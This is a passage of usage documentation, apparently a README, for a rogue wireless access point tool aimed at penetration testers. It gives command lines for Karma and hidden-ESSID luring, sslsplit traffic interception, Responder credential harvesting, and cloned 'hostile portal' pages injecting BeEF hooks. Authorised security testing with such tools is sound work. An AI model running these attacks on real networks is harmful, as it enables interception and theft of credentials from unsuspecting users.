### Performing karma attacks
```
python rogue.py -i wlan0 -h g -c 6 --auth open --internet --karma
```
When performing the Karma attack, rogue will listen for probe requests, intercept the request packet and responds with a probe response. KARMA-vulnerable clients will then begin the association process automatically.

### Performing hidden ESSID attacks
```
python rogue.py -i wlan0 -h g -c 6 --auth open --internet --essid-mask 1
```

### Combinding hidden ESSID and karma attacks
```
python rogue.py -i wlan0 -h g -c 6 --auth open --internet --essid-mask 1 --karma
```

### Performing `sslsplit` attacks
```
python rogue.py --cert-wizard
python rogue.py --sslsplit --cert-nopass
python rogue.py -i wlan0 -h g -c 6 --auth open --internet --sslsplit
```
*Note: This attack is only viable when the target web application does not have a HSTS policy defined.*

### Performing `responder` attacks
By providing the `--responder` argument, rogue will automatically start a typical responder instance operating on the wireless AP interface. This will allow penetration testers to begin broadly collect AD credentials transmitted by connected victim devices.
```
python rogue.py -i wlan0 -h g -c 6 --auth open --internet --responder
```

### Cloning websites
Cloning website feature is meant to allow penetration testers to clone a website, such as a captive portal, to connected victims. Once a website has been cloned, rogue can use the `--hostile-portal` argument to serve the cloned website.
```
python rogue.py --clone-wizard --clone-target https://www.example.com/
```

### Hostile Portal
After a website has been cloned, the `--hostile-portal` argument allows the website to be served to the connected victim. With the inclusion of the `--ssl` argument will serve the cloned site over HTTPS. The purpose of the hostile portal attacks is to enable penetration testers to target connected devices in a manner which will allow the device to be compromised. This is done by inserting a hook into the cloned website which is triggered by connected victims when the page is viewed.

*Note: Currently there is no integration between the toolkit and a DNS service. This means an DNS service and the corrosponding DNS entry for the cloned site must be manually configured.*

#### Hostile Portal with BeEF
The beEF hook will be inserted into the target page. When this target page is viewed, the hook will cause the  victim's browser to be redirected to the BeEF framework. 
```
python rogue.py --clone-wizard --clone-target https://www.example.com/
python rogue.py -i wlan0 -h g -c 6 --auth open --internet --hostile-portal --hostile-mode beef --hostile-location /var/www/html/www.example.com
```

#### Hostile Portal with responder
This attack is aimed specifically at environments where Internet Explorer (IE) or Microsoft Edge are the prominate web browsers. These browsers will automatically try and resolve UNC paths provided in the `src` attribute of HTML tags. Due this behaviour, Responder can be used to collect AD credentials which can be used in future attacks against the domain. 
```
python rogue.py --clone-wizard --clone-target https://www.example.com/
python rogue.py -i wlan0 -h g -c 6 --auth open --internet --hostile-portal --hostile-mode responder --hostile-location /var/www/html/www.example.com
```
*Note: This attack will only work successfully in the following cases, against older versions of IE, or if host's has been configured to allow IE to access content via file:// or if the hostname/IP address of the responder host has been included in the "Trusted Sites" settings.*